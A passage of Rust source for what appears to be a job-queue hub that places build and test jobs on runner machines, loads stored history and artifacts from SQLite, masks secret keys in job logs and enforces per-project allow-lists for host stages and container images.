        return out;
    };
    out.command = command;
    out.select = Some(select);
    out
}

/// Whether a job's suite supports row selection: a parser that reads rows, a dialect that renders the selection, listed
/// rows, and a command with [`ROWS`] as one item.
pub fn selects_rows(spec: &JobSpec, suite: Option<&Suite>) -> bool {
    suite.is_some_and(|s| {
        !matches!(s.parser.as_str(), "" | "exit")
            && s.dialect.is_some()
            && !s.listed.is_empty()
            && spec.command.iter().any(|a| a == ROWS)
    })
}

/// The history row a runner's result leaves: a pass or a red, undisturbed (a disturbed run's time says little, and
/// `rq_history` keeps no mark for it); none otherwise. `rq_history` keeps no grant either.
fn hist_row(spec: &JobSpec, machine: &str, result: &Value, now: u64) -> Option<HistRow> {
    let verdict = verdict_of(result)?;
    let full_run = matches!(verdict, forseti::Verdict::Pass | forseti::Verdict::Red);
    if !full_run || result["disturbed"].as_bool() == Some(true) {
        return None;
    }
    Some(HistRow {
        key: forseti::history_key(spec),
        machine: machine.into(),
        grant: no_grant(),
        wall_s: result["wall_s"].as_f64()?,
        cpu_s: result["cpu_s"].as_f64().unwrap_or(0.0),
        mem_peak_mib: result["mem_peak_mib"].as_u64().unwrap_or(0),
        verdict,
        disturbed: false,
        at: now,
        // set by the queue for a runner's start it knew to be warm (its slot and image there)
        warm: result["warm"].as_bool() == Some(true),
        // the runner measures the job's folder at its end (build dir and outputs)
        disk_gib: result["disk_gib"].as_u64(),
        io_mib: result["io_mib"].as_u64().unwrap_or(0),
    })
}

/// RESULT with the counts, rows and failing names of every attempt's ROWS (`attempts::union_result`, under SPEC's
/// `expect`), and the `split` line when they came from more than one attempt; RESULT as it is with no rows.
fn merged(result: &Value, rows: &Rows, spec: &JobSpec, suite: Option<&Suite>) -> Value {
    if rows.is_empty() {
        return result.clone();
    }
    let mut out = attempts::union_result(result, rows, &spec.expect);
    let split = suite.and_then(|s| crate::exec::summary::split_line(&s.listed, &rows.union()));
    if let (Some(line), Some(o)) = (split, out.as_object_mut()) {
        o.insert("split".into(), line.into());
    }
    out
}

fn no_grant() -> forseti::Grant {
    forseti::Grant {
        cores: 0,
        mem_cap_mib: 0,
        reserve_mib: 0,
    }
}

/// A row `rq_rows` kept.
#[derive(Clone, Debug)]
pub struct StoredRow {
    pub job: String,
    pub attempt: u32,
    pub row: String,
    pub verdict: String,
    pub machine: String,
}

/// The rows and the history `runtime.db` kept, for [`Queue::restore_kept`].
#[derive(Clone, Debug, Default)]
pub struct Kept {
    pub rows: Vec<StoredRow>,
    /// Oldest first, as they were learned from.
    pub history: Vec<HistRow>,
    /// The machine the user moved each recorded session's next jobs to (`asession.machine`): (session, machine).
    pub prefs: Vec<(String, String)>,
    /// The artifact index's rows (`artifacts`).
    pub artifacts: Vec<artifacts::Row>,
    /// The pass records (`pass_records`).
    pub records: Vec<super::records::Record>,
    /// The unit lists of the stages' last runs (`pass_units`).
    pub unit_lists: Vec<UnitList>,
    /// The resource graph's events (`graph_event`), oldest first.
    pub graph: Vec<super::graph::Event>,
}

/// What `rq_rows`, `rq_history`, `artifacts` and `pass_records` hold.
pub async fn kept(db: &urdr::Handle) -> Kept {
    let rows = db
        .read(|c| {
            let mut st = c.prepare("select job, attempt, row, verdict, machine from rq_rows")?;
            let rows = st
                .query_map([], |r| {
                    Ok(StoredRow {
                        job: r.get(0)?,
                        attempt: r.get::<_, i64>(1)?.max(0) as u32,
                        row: r.get(2)?,
                        verdict: r.get(3)?,
                        machine: r.get(4)?,
                    })
                })?
                .collect::<Result<Vec<_>, _>>()?;
            Ok(rows)
        })
        .await
        .unwrap_or_else(|e| {
            tracing::warn!("runners: the rows in runtime.db: {e}");
            vec![]
        });
    let history = db
        .read(|c| {
            let mut st = c.prepare(
                "select key, machine, warm, wall, cpu, peak_mib, verdict, at, io_mib from rq_history order by at, rowid",
            )?;
            let rows = st
                .query_map([], |r| {
                    Ok((
                        r.get::<_, String>(0)?,
                        r.get::<_, String>(1)?,
                        r.get::<_, bool>(2)?,
                        r.get::<_, f64>(3)?,
                        r.get::<_, f64>(4)?,
                        r.get::<_, Option<i64>>(5)?,
                        r.get::<_, String>(6)?,
                        r.get::<_, f64>(7)?,
                        r.get::<_, i64>(8)?,
                    ))
                })?
                .collect::<Result<Vec<_>, _>>()?;
            Ok(rows)
        })
        .await
        .unwrap_or_else(|e| {
            tracing::warn!("runners: the history in runtime.db: {e}");
            vec![]
        })
        .into_iter()
        .filter_map(|(key, machine, warm, wall_s, cpu_s, peak, verdict, at, io_mib)| {
            Some(HistRow {
                key,
                machine,
                grant: no_grant(),
                wall_s,
                cpu_s,
                mem_peak_mib: peak.unwrap_or(0).max(0) as u64,
                verdict: serde_json::from_str(&verdict).ok()?,
                disturbed: false,
                at: at.max(0.0) as u64,
                warm,
                disk_gib: None,
                io_mib: io_mib.max(0) as u64,
            })
        })
        .collect();
    let prefs = db
        .read(|c| {
            let mut st =
                c.prepare("select sid, machine from asession where machine is not null")?;
            let rows = st
                .query_map([], |r| Ok((r.get(0)?, r.get(1)?)))?
                .collect::<Result<Vec<_>, _>>()?;
            Ok(rows)
        })
        .await
        .unwrap_or_else(|e| {
            tracing::warn!("runners: the sessions' machines in runtime.db: {e}");
            vec![]
        });
    let artifacts = db
        .read(|c| {
            let mut st = c.prepare(
                "select key, role, project, kind, use_, route, runner, job, state, size, made, last_used, pins \
                 from artifacts",
            )?;
            let rows = st
                .query_map([], |r| {
                    Ok((
                        r.get::<_, String>(0)?,
                        r.get::<_, String>(1)?,
                        r.get::<_, String>(2)?,
                        r.get::<_, String>(3)?,
                        r.get::<_, String>(4)?,
                        r.get::<_, Option<String>>(5)?,
                        r.get::<_, Option<String>>(6)?,
                        r.get::<_, Option<String>>(7)?,
                        r.get::<_, String>(8)?,
                        r.get::<_, i64>(9)?,
                        r.get::<_, i64>(10)?,
                        r.get::<_, i64>(11)?,
                        r.get::<_, String>(12)?,
                    ))
                })?
                .collect::<Result<Vec<_>, _>>()?;
            Ok(rows)
        })
        .await
        .unwrap_or_else(|e| {
            tracing::warn!("runners: the artifacts in runtime.db: {e}");
            vec![]
        })
        .into_iter()
        .filter_map(
            |(key, role, project, kind, use_, route, runner, job, state, size, made, used, pins)| {
                Some(artifacts::Row {
                    key: forseti::ArtifactKey(key),
                    role: match role.as_str() {
                        "gate" => forseti::Role::Gate,
                        "author" => forseti::Role::Author,
                        _ => return None,
                    },
                    project: forseti::ProjectId(project),
                    kind,
                    use_,
                    route,
                    runner,
                    job: job.map(JobId),
                    state: artifacts::State::from_name(&state)?,
                    size: size.max(0) as u64,
                    made: made.max(0) as u64,
                    last_used: used.max(0) as u64,
                    pins: pins
                        .split('\n')
                        .filter(|p| !p.is_empty())
                        .map(String::from)
                        .collect(),
                })
            },
        )
        .collect();
    let records = db
        .read(|c| {
            let mut st = c.prepare(
                "select stage, key, unit, project, role, machine, \"commit\", dirty, tag, tests, at, last_hit \
                 from pass_records",
            )?;
            let rows = st
                .query_map([], |r| {
                    Ok((
                        r.get::<_, String>(0)?,
                        r.get::<_, String>(1)?,
                        r.get::<_, String>(2)?,
                        r.get::<_, String>(3)?,
                        r.get::<_, String>(4)?,
                        r.get::<_, String>(5)?,
                        r.get::<_, String>(6)?,
                        r.get::<_, i64>(7)?,
                        r.get::<_, Option<String>>(8)?,
                        r.get::<_, i64>(9)?,
                        r.get::<_, i64>(10)?,
                        r.get::<_, i64>(11)?,
                    ))
                })?
                .collect::<Result<Vec<_>, _>>()?;
            Ok(rows)
        })
        .await
        .unwrap_or_else(|e| {
            tracing::warn!("runners: the pass records in runtime.db: {e}");
            vec![]
        })
        .into_iter()
        .filter_map(
            |(stage, key, unit, project, role, machine, commit, dirty, tag, tests, at, last_hit)| {
                Some(super::records::Record {
                    stage,
                    key,
                    unit,
                    project,
                    role: match role.as_str() {
                        "gate" => forseti::Role::Gate,
                        "author" => forseti::Role::Author,
                        _ => return None,
                    },
                    machine,
                    commit,
                    dirty: dirty != 0,
                    tag,
                    tests: tests.max(0) as u32,
                    at: at.max(0) as u64,
                    last_hit: last_hit.max(0) as u64,
                })
            },
        )
        .collect();
    let unit_lists = db
        .read(|c| {
            let mut st =
                c.prepare("select project, role, stage, tree_key, units from pass_units")?;
            let rows = st
                .query_map([], |r| {
                    Ok(UnitList {
                        project: r.get(0)?,
                        role: r.get(1)?,
                        stage: r.get(2)?,
                        tree_key: r.get(3)?,
                        units: r.get(4)?,
                    })
                })?
                .collect::<Result<Vec<_>, _>>()?;
            Ok(rows)
        })
        .await
        .unwrap_or_else(|e| {
            tracing::warn!("runners: the unit lists in runtime.db: {e}");
            vec![]
        });
    let graph = db.read(super::graph::load).await.unwrap_or_else(|e| {
        tracing::warn!("runners: the graph's events in runtime.db: {e}");
        vec![]
    });
    Kept {
        rows,
        history,
        prefs,
        artifacts,
        records,
        unit_lists,
        graph,
    }
}

/// The units a unit-keyed stage listed on its last run (`pass_units`): what `jobs green` keys the gate's stages from.
/// UNITS is the listing as `NAME DIR DEP…` lines, TREE_KEY the frozen tree it was listed at.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct UnitList {
    pub project: String,
    pub role: String,
    pub stage: String,
    pub tree_key: String,
    pub units: String,
}

/// A keyed attempt's log as the hub writes it: every key sent masked, and how far into the runner's log it has read.
struct Redacting {
    r: Redactor,
    /// The runner's offset the hub's copy has taken in (what it wrote, and what the redactor holds back).
    consumed: u64,
}

/// How the queue is made.
pub struct QueueCfg {
    /// The hub's id at a runner's `hello`.
    pub hub_id: String,
    /// `<state>/hub/exec`: each job's folder, where a runner's log frames go.
    pub exec_root: PathBuf,
    pub local: LocalRunner,
    /// `runtime.db`; none: the queue's other state lives in memory only (unit tests).
    pub db: Option<urdr::Handle>,
    /// The `runtime.db` file the job store ([`super::job::Store`]) opens its own connection on: `<state>/hub/runtime.db`
    /// (a test's own file when `db` is none).
    pub store: PathBuf,
}

/// The queue.
pub struct Queue {
    st: Mutex<St>,
    local: LocalRunner,
    hub_id: String,
    exec_root: PathBuf,
    db: Option<mpsc::UnboundedSender<Db>>,
    links: mpsc::UnboundedSender<LinkEvent>,
    /// Told when a job enters the queue, so an idle tick loop wakes.
    wake: tokio::sync::Notify,
    /// Told at every link event, so a caller waiting for a new link to settle ([`Queue::settled`]) looks again.
    heard: tokio::sync::Notify,
    /// The job keys the hub holds, and their audit.
    keys: Arc<Keys>,
    /// The logs of keyed attempts, redacted as they are written (by attempt).
    redact: Mutex<HashMap<(String, u32), Redacting>>,
    /// What each job here uses (MiB), read at each tick ([`Queue::read_local_use`]); none: the jobs here count as
    /// using nothing beyond their reservations.
    local_use: Mutex<Option<LocalUse>>,
    /// Told of every check that ends ([`Queue::on_check_ended`]).
    check_cb: Mutex<Vec<CheckEndedCb>>,
}

/// A listener of finished checks.
type CheckEndedCb = Box<dyn Fn(&runstav::methods::runners::CheckEnded) + Send + Sync>;

/// The reader of a job's use on this machine, by job id: its slice's memory less page cache, in MiB.
pub type LocalUse = Box<dyn Fn(&str) -> Option<u64> + Send + Sync>;

/// The log file of attempt R of a job whose current attempt is CURRENT.
fn log_file(root: &std::path::Path, r: &JobRef, late: bool) -> PathBuf {
    let dir = root.join(&r.job);
    if late {
        dir.join(format!("log.{}", r.attempt))
    } else {
        dir.join("log")
    }
}

/// The queue's [`Route`]: a frame counts only for an attempt placed on that runner with that nonce.
struct QRoute(Weak<Queue>);

impl Route for QRoute {
    fn log_path(&self, runner: &str, r: &JobRef) -> Option<PathBuf> {
        let q = self.0.upgrade()?;
        let late = q.lock().attempts.frame_ok(runner, r)?;
        let path = log_file(&q.exec_root, r, late);
        if let Some(dir) = path.parent()
            && let Err(e) = std::fs::create_dir_all(dir)
        {
            tracing::warn!("runners: {}: {e}", dir.display());
            return None;
        }
        Some(path)
    }

    /// A keyed job's log goes through its attempt's redactor: every key sent to it masked before the hub's copy holds
    /// it. One with no redactor (a hub restarted before its keys came back) keeps none of it.
    fn write_log(
        &self,
        runner: &str,
        r: &JobRef,
        offset: u64,
        bytes: &[u8],
    ) -> Option<std::io::Result<u64>> {
        let q = self.0.upgrade()?;
        let keyed = q
            .lock()
            .store
            .get(&r.job)
            .is_some_and(|j| !j.place.keys.is_empty());
        if !keyed {
            let path = self.log_path(runner, r)?;
            return Some(super::link::append_at(&path, offset, bytes));
        }
        // the path first: the queue's lock is never taken under the redactors' (the queue takes them in that order)
        let path = self.log_path(runner, r)?;
        let key = (r.job.clone(), r.attempt);
        let mut red = saman::lock(&q.redact);
        let Some(rd) = red.get_mut(&key) else {
            tracing::info!(
                "runners: {runner}: the log of keyed job {} attempt {} is not kept: its keys aren't back yet",
                r.job,
                r.attempt
            );
            return None;
        };
        if offset > rd.consumed {
            return Some(Err(std::io::Error::new(
                std::io::ErrorKind::InvalidData,
                format!(
                    "a log chunk at {offset}, past the copy's end at {}",
                    rd.consumed
                ),
            )));
        }
        let skip = (rd.consumed - offset) as usize;
        if skip < bytes.len() {
            let out = rd.r.redact(&bytes[skip..]);
            rd.consumed += (bytes.len() - skip) as u64;
            if let Err(e) = append_end(&path, &out) {
                return Some(Err(e));
            }
        }
        Some(Ok(rd.consumed))
    }
}

/// A `returned` frame's piece of what an attempt gave back.
struct Piece<'a> {
    what: &'a str,
    offset: u64,
    total: u64,
    sha256: &'a Sha256,
    left: &'a [(String, String)],
    kept: bool,
    bytes: &'a [u8],
}

/// The file of the job folder DIR that holds what its attempt returned of WHAT (`patch`, `outputs`), with EXT
/// (`""`: the whole, checked; `.part`: while it comes; `.left`: what the runner left out, a `path: why` a line;
/// `.kept`: its size, when it stayed on the runner for a fetch).
pub fn returned_file(dir: &std::path::Path, what: &str, ext: &str) -> PathBuf {
    dir.join(format!("returned.{what}{ext}"))
}

/// Appends BYTES at the end of the file at PATH.
fn append_end(path: &std::path::Path, bytes: &[u8]) -> std::io::Result<()> {
    use std::io::Write;
    crate::fsio::append(path, true)?.write_all(bytes)
}

fn nonce() -> Nonce {
    let mut b = [0u8; 16];
    use std::io::Read;
    if let Err(e) = std::fs::File::open("/dev/urandom").and_then(|mut f| f.read_exact(&mut b)) {
        panic!("runners: no random bytes for a nonce: {e}");
    }
    Nonce(b)
}

/// The words a waiting job shows.
pub fn wait_text(r: &WaitReason) -> String {
    match r {
        WaitReason::Needs(j) => format!("waits for job {j}"),
        WaitReason::Behind(p) => format!("behind priority {} work", p.number()),
        WaitReason::NoRoom { need_mib, free_mib } => {
            format!("needs {need_mib} MiB of memory; {free_mib} MiB is free for jobs")
        }
        WaitReason::HeadProtection(j) => format!("room is kept for job {j}"),
        WaitReason::State { dir, holder } => {
            format!("{} is held by job {holder}", dir.display())
        }
        WaitReason::IoBandwidth {
            need_mbps,
            free_mbps,
        } => format!("needs {need_mbps:.0} MiB/s of disk bandwidth; {free_mbps:.0} MiB/s is free"),
        WaitReason::IslandBusy => "the timing island is busy".into(),
        WaitReason::NoIsland => {
            "its machine has no timing island (a whole-machine run asks for whole_machine)".into()
        }
        WaitReason::DrainWaits => "the machine is draining".into(),
        WaitReason::DesktopUnreachable { .. } => "its runner can't be reached".into(),
        WaitReason::SpillIn { minutes } => format!("may go to a runner in {minutes} min"),
        WaitReason::DiskLow => "the disk is below its floor".into(),
        WaitReason::OnBattery => "this machine is on battery".into(),
        WaitReason::Pressure { what, value, limit } => {
            format!("{what} pressure is {value:.0} % (the limit is {limit:.0} %)")
        }
        WaitReason::Gap { secs } => format!("the next start is in {secs} s"),
        WaitReason::Threads => "every job slot of the machine is in use".into(),
        WaitReason::Trust(why) => why.clone(),
        WaitReason::Pinned => "its machine can't take it now".into(),
        WaitReason::NeedsLogin => "its runner needs a login".into(),
        WaitReason::NeedsKeys => "its runner needs keys".into(),
        WaitReason::CloudCap(why) => why.clone(),
        WaitReason::Benched => "its runner is benched".into(),
        WaitReason::Mode => "the project's send mode keeps it on this machine".into(),
        WaitReason::Os(Os::Macos) => "needs a Mac runner".into(),
        WaitReason::Os(Os::Linux) => "needs a Linux machine".into(),
        WaitReason::Features(f) => {
            // a Mac's Homebrew packages are the user's to install (the runner user never writes into Homebrew); its
            // toolchains go into the runner's folder at its next check
            let brew: Vec<&str> = f
                .iter()
                .filter_map(|x| x.strip_prefix("brew:"))
                .map(|x| x.split('@').next().unwrap_or(x))
                .collect();
            let mut hints = vec![];
            if !brew.is_empty() {
                hints.push(format!("on the Mac, brew install {}", brew.join(" ")));
            }
            if f.iter().any(|x| x.starts_with("tool:")) {
                hints.push("`drgnx runner check` on the Mac installs the toolchains".to_string());
            }
            if hints.is_empty() {
                format!("no machine has {}", f.join(", "))
            } else {
                format!("no machine has {}: {}", f.join(", "), hints.join("; "))
            }
        }
        WaitReason::Matrix => "the matrix keeps it on this machine".into(),
        WaitReason::AwaitingConfirm => "its runner waits for your confirm".into(),
        WaitReason::NoRunner => "no machine may take it".into(),
        WaitReason::NotRegistered(why) => why.clone(),
        WaitReason::NotAllowed(why) => why.clone(),
        WaitReason::OutputBusy { output } => {
            format!("every build folder of its `{output}` output is held by a running job")
        }
        WaitReason::DiskAlloc => {
            "btrfs has under 4 GiB unallocated: a heavy job waits (`runner disk` shows the balance command)".into()
        }
        WaitReason::DiskNetwork => {
            "the runner's work disk is a network filesystem: a heavy job never places there".into()
        }
        WaitReason::DiskReadOnly => {
            "the runner's work disk went read-only (a remount after errors): it waits".into()
        }
    }
}

/// What a project's `host` allow-list holds for the stage SPEC runs: its name and a hash of its command, so a stage
/// whose command changed (a pull request's) is not the one the user allowed.
pub fn host_value(spec: &JobSpec) -> String {
    let hash = forseti::passkey::entry_hash(&format!("{:?}|{:?}", spec.command, spec.derived.env));
    format!("{}@{}", spec.name, &hash[..hash.len().min(12)])
}

/// Why JOB may not be placed for its project's allow-lists, with the command that allows it: the digest it pulls is on
/// no `image` list of its project (an index entry allows the platforms it lists). A job that pulls nothing is allowed.
fn not_allowed(allow: &super::allow::Allow, job: &Job) -> Option<WaitReason> {
    // a `host` stage runs on the machine, not in a container: only where its project allows that stage
    // the allowed value is the stage's name and a hash of its command, so a change of the command (a branch's) is not
    // what the user allowed
    if job.spec.derived.host {
        let value = host_value(&job.spec);
        if !allow.allowed(&job.spec.project, "host", &value) {
            return Some(WaitReason::NotAllowed(format!(
                "it runs on the host, which {} does not allow for the stage {} as it is now: `drgnx jobs allow {} host {value}`",
                job.spec.project, job.spec.name, job.spec.project
            )));
        }
    }
    let image = job.spec.derived.build.as_ref()?.image.as_ref()?;
    let digest = image.digest.as_deref()?;
    let project = &job.spec.project;
    (!allow.image_allowed(project, digest, image.index.as_deref())).then(|| {
        WaitReason::NotAllowed(format!(
            "it pulls {digest} from {}, which {project} does not allow: `drgnx jobs allow {project} image {digest}`",
            image.repo
        ))
    })
}

/// The verdict in a runner's `result.json`.
pub fn verdict_of(result: &Value) -> Option<forseti::Verdict> {
    serde_json::from_value(result.get("verdict")?.clone()).ok()
}

impl Queue {
    /// The queue, and the receiver of its runners' link events (the job layer pumps them into [`Queue::on_link`]).
    pub fn new(cfg: QueueCfg) -> (Arc<Queue>, mpsc::UnboundedReceiver<LinkEvent>) {
        let db = cfg.db.map(|handle| {
            let (tx, mut rx) = mpsc::unbounded_channel::<Db>();
            crate::clock::spawn("runners:queue-db", async move {
                while let Some(op) = rx.recv().await {
                    match op {
                        Db::Op(op) => {
                            if let Err(e) = handle.write(op).await {
                                tracing::warn!("runners: the queue's runtime.db write: {e}");
                            }
                        }
                        Db::Flush(done) => {
                            crate::soft::done(done.send(()), "done send");
                        }
                    }
                }
            });
            tx
        });
        let (links, rx) = mpsc::unbounded_channel();
        let store = match jb::Store::open(&cfg.store) {
            Ok(s) => s,
            // the hub opened (and migrated) this file before the queue: a store that can't open is no queue at all
            Err(e) => panic!(
                "runners: the job store at {}: {}",
                cfg.store.display(),
                e.message()
            ),
        };
        let mut st = St::new(store);
        // the disk register writes its rows through the queue's store thread
        if let Some(tx) = db.clone() {
            st.disk = super::disk::DiskRegister::new().with_persist(move |op| {
                crate::soft::done(tx.send(Db::Op(op)), "db send");
            });
        }
        let q = Queue {
            st: Mutex::new(st),
            local: cfg.local,
            hub_id: cfg.hub_id,
            exec_root: cfg.exec_root,
            db,
            links,
            wake: tokio::sync::Notify::new(),
            heard: tokio::sync::Notify::new(),
            keys: Arc::default(),
            redact: Mutex::default(),
            local_use: Mutex::default(),
            check_cb: Mutex::default(),
        };
        (Arc::new(q), rx)
    }

    fn lock(&self) -> std::sync::MutexGuard<'_, St> {
        saman::lock(&self.st)
    }

    fn redactors(&self) -> std::sync::MutexGuard<'_, HashMap<(String, u32), Redacting>> {
        saman::lock(&self.redact)
    }

    /// The job keys the hub holds, and their audit.
    pub fn keys(&self) -> &Arc<Keys> {
        &self.keys
    }

    /// The disk notices the register decided (the balance notice, its "cleared"), told to the user's connections as the
    /// hub's `notice` event with a condition's life (the editor takes it away on the clear). A hosted runner has no
    /// user: its notice is a line in the log of the jobs there, and here only a hub-log line.
    fn tell_disk_notices(&self, st: &mut St) {
        for n in st.disk.take_notices() {
            let id = format!("disk-notice:{}", n.machine);
            if n.route == crate::runners::disk::NoticeRoute::JobLog {
                tracing::warn!(machine = %n.machine, "runners: {}", n.log_line());
                continue;
            }
            let text = match &n.command {
                Some(c) => format!("{}\nrun: {c}", n.text),
                None => n.text.clone(),
            };
            let data = if n.clear {
                json!({"source": "hub", "severity": "info", "id": id, "life": "condition",
                       "text": n.text, "clear": true})
            } else {
                json!({"source": "hub", "severity": "warn", "id": id, "life": "condition", "text": text})
            };
            self.keys.tell_event("notice", data);
        }
    }

    /// `runners/keys`: PAIRS held from now on. Started attempts still waiting for one get it now; a keyed attempt
    /// whose log waited for its keys (a hub restart) is attached again from where the hub's copy ends. The names now
    /// held.
    pub fn take_keys(
        &self,
        pairs: impl IntoIterator<Item = (String, secrecy::SecretString)>,
        now: u64,
    ) -> Vec<String> {
        let held = self.keys.take(pairs);
        let mut st = self.lock();
        let waiting: Vec<(String, u32)> = st.keyed.keys().cloned().collect();
        for (job, attempt) in waiting {
            self.send_keys(&mut st, &job, attempt, now);
        }
        // the keyed attempts on runners with no redactor yet: once every key of theirs is held, their logs are taken
        // in again
        let mut attach = vec![];
        for j in st.store.live() {
            let Some(runner) = j.phase.runner() else {
                continue;
            };
            if j.place.keys.is_empty() || !self.keys.missing(&j.place.keys).is_empty() {
                continue;
            }
            let Some((attempt, a)) = st.attempts.current(&j.id) else {
                continue;
            };
            if !a.state.open() || self.redactors().contains_key(&(j.id.clone(), attempt)) {
                continue;
            }
            attach.push((j.id.clone(), attempt, a.nonce, runner.to_string()));
        }
        for (job, attempt, nonce, runner) in attach {
            let r = JobRef {
                job: job.clone(),
                attempt,
                nonce,
            };
            let from = self.new_redactor(&st, &r, true);
            if let Some(rr) = st.runners.get(&runner) {
                rr.session.send(Frame::Attach {
                    r,
                    log_offset: from,
                });
            }
        }
        held
    }

    /// Attempt R's redactor, over every key of its job the hub holds; its log is taken in from where the hub's copy
    /// ends (FROM_COPY), or from the start (a new attempt). Where it starts.
    fn new_redactor(&self, st: &St, r: &JobRef, from_copy: bool) -> u64 {
        let names = st.job(&r.job).map(|j| j.place.keys).unwrap_or_default();
        let values: Vec<secrecy::SecretString> =
            names.iter().filter_map(|n| self.keys.value(n)).collect();
        let late = st
            .attempts
            .current(&r.job)
            .is_some_and(|(n, _)| n != r.attempt);
        let consumed = if from_copy {
            std::fs::metadata(log_file(&self.exec_root, r, late)).map_or(0, |m| m.len())
        } else {
            0
        };
        self.redactors().insert(
            (r.job.clone(), r.attempt),
            Redacting {
                r: Redactor::new(&values),
                consumed,
            },
        );
        consumed
    }

    /// Sends JOB's started attempt ATTEMPT the keys it hasn't had yet (those the hub holds), and masks each in its log.
    fn send_keys(&self, st: &mut St, job: &str, attempt: u32, now: u64) {
        let Some(q) = st.job(job) else {
            st.keyed.remove(&(job.to_string(), attempt));
            return;
        };
        let names = q.place.keys;
        let Some(runner) = q.phase.runner().map(String::from) else {
            return;
        };
        let Some(a) = st.attempts.attempt(job, attempt) else {
            return;
        };
        let r = JobRef {
            job: job.to_string(),
            attempt,
            nonce: a.nonce,
        };
        let sent = st
            .keyed
            .get(&(job.to_string(), attempt))
            .cloned()
            .unwrap_or_default();
        let want: Vec<String> = names.into_iter().filter(|n| !sent.contains(n)).collect();
        if want.is_empty() {
            return;
        }
        let Some(rr) = st.runners.get(&runner) else {
            return;
        };
        // masked before it can reach the job, so before it can reach its log
        {
            let mut red = self.redactors();
            if let Some(rd) = red.get_mut(&(job.to_string(), attempt)) {
                for v in want.iter().filter_map(|n| self.keys.value(n)) {
                    rd.r.add(&v);
                }
            }
        }
        let link = |f: Frame| rr.session.send(f);
        let out = keys::send(&link, &runner, rr.r.trust, &[], &r, &want, &self.keys, now);
        if let Some(why) = out.refused {
            tracing::warn!("runners: {job}: {why}");
        }
        st.keyed
            .entry((job.to_string(), attempt))
            .or_default()
            .extend(out.sent);
    }

    fn persist(&self, op: DbOp) {
        if let Some(db) = &self.db {
            crate::soft::done(db.send(Db::Op(op)), "db send");
        }
    }

    /// Waits until every write queued so far is done.
    pub async fn flush(&self) {
        if let Some(db) = &self.db {
            let (tx, rx) = tokio::sync::oneshot::channel();
            if db.send(Db::Flush(tx)).is_ok() {
                crate::soft::done(rx.await, "queue");
            }
        }
    }

    /// Where a runner's session sends its events.
    pub fn link_events(&self) -> mpsc::UnboundedSender<LinkEvent> {
        self.links.clone()
    }

    /// The [`Route`] runners' sessions write logs through.
    pub fn route(self: &Arc<Self>) -> Arc<dyn Route> {
        Arc::new(QRoute(Arc::downgrade(self)))
    }

    /// Whether a runner of that name is known.
    pub fn has_runner(&self, name: &str) -> bool {
        self.lock().runners.contains_key(name)
    }

    /// Runner NAME's row.
    pub fn runner(&self, name: &str) -> Option<RunnerRow> {
        let st = self.lock();
        let r = st.runners.get(name)?;
        let state = match &r.state {
            RunnerState::Ready => "ready".to_string(),
            RunnerState::Benched(why) => r
                .strikes
                .text()
                .unwrap_or_else(|| format!("benched: {why}")),
            RunnerState::NeedsLogin(cmd) => format!("needs a login: {cmd}"),
            RunnerState::NeedsKeys => "needs keys".into(),
            RunnerState::AwaitingConfirm => "waits for your confirm".into(),
            RunnerState::Unreachable { .. } => "unreachable".into(),
            RunnerState::Sleeping { .. } => "sleeping".into(),
            RunnerState::Draining => "draining".into(),
            RunnerState::Preempting => "preempting".into(),
        };
        Some(RunnerRow {
            state,
            strikes: r.strikes.count(),
            last: r.strikes.last().map(String::from),
            checked: r.checked,
        })
    }

    /// Runner NAME's health check is due at the next tick.
    pub fn check_now(&self, name: &str) {
        if let Some(r) = self.lock().runners.get_mut(name) {
            r.next_check = 1;
        }
    }

    /// Whether runner NAME has no link and wants one: it is out of reach, or benched with its link gone (a benched
    /// runner returns by a health check, which needs a link). One that waits on a login or on its user does not.
    pub fn needs_redial(&self, name: &str) -> bool {
        self.lock().runners.get(name).is_some_and(|r| {
            matches!(
                r.state,
                RunnerState::Unreachable { .. }
                    | RunnerState::Sleeping { .. }
                    | RunnerState::Benched(_)
                    | RunnerState::Ready
            ) && r.session.ended()
        })
    }

    /// How many runners are known.
    pub fn runners(&self) -> usize {
        self.lock().runners.len()
    }

    /// This machine's job slots, `(all, free)`: what it takes at once ([`LocalRunner::slots`], never fewer than run
    /// here now) and how many of them no queued job here holds.
    pub fn local_slots(&self) -> (usize, usize) {
        let running = self.lock().local_running.len();
        let all = self.local.slots().max(running);
        (all, all - running)
    }

    /// Whether a tick has work: a job waits or is stopping, an attempt is on a runner (its grace may end), or an end
    /// is still to be told.
    pub fn busy(&self) -> bool {
        let st = self.lock();
        !st.runners.is_empty()
            || !st.outbox.is_empty()
            || st.store.live().iter().any(|j| {
                !matches!(
                    j.phase,
                    Phase::Running {
                        site: Site::Local,
                        ..
                    }
                )
            })
    }

    /// Returns once the queue may have become busy (a job entered it) since the last call.
    pub async fn woken(&self) {
        self.wake.notified().await
    }

    /// The room job ID holds here until the slot is dropped (its end, or a launch that failed).
    pub fn slot(self: &Arc<Self>, id: &str) -> Slot {
        Slot {
            q: self.clone(),
            id: id.into(),
        }
    }

    /// A runner the queue may place on, over SESSION: it says `hello` now and is ready at its `hello-ok`.
    pub fn add_runner(&self, r: RemoteRunner, session: Session) {
        session.send(Frame::Hello {
            version: PROTO_VERSION,
            hub_id: self.hub_id.clone(),
        });
        let name = r.name.clone();
        self.lock().runners.insert(
            name,
            Remote {
                r,
                session,
                state: RunnerState::Unreachable { since: 0 },
                strikes: Strikes::default(),
                next_check: 0,
                check: None,
                skew: None,
                linger: true,
                ready: None,
                synced: vec![],
                features: vec![],
                enabled: BTreeSet::new(),
                checked: None,
            },
        );
    }

    /// Runner NAME's features as its probe offered them (the registry's record at a link; each health check's probe
    /// after).
    pub fn set_features(&self, name: &str, features: Vec<String>) {
        if let Some(r) = self.lock().runners.get_mut(name) {
            r.features = features;
        }
    }

    /// The allow-lists as `runtime.db` holds them (`kv` rows `allow/<project>/<class>`), loaded once at the start.
    pub fn load_allow(&self, rows: Vec<(String, String)>) {
        self.lock().allow = super::allow::Allow::from_kv(rows);
    }

    /// VALUE added to (ON) or removed from PROJECT's CLASS allow-list, kept in `runtime.db`; the list after.
    pub fn set_allow(
        &self,
        project: &ProjectId,
        class: &str,
        value: &str,
        on: bool,
    ) -> villa::Result<Vec<String>> {
        let (list, json) = self.lock().allow.set(project, class, value, on)?;
        let key = super::allow::kv_key(project.as_str(), class);
        self.persist(Box::new(move |c| {
            c.execute(
                "insert into kv(key, value) values (?1, ?2) on conflict(key) do update set value = excluded.value",
                [&key, &json],
            )
            .map(|_| ())?;
            Ok(())
        }));
        Ok(list)
    }

    /// PROJECT's CLASS allow-list.
    pub fn allow_list(&self, project: &ProjectId, class: &str) -> Vec<String> {
        self.lock().allow.list(project, class)
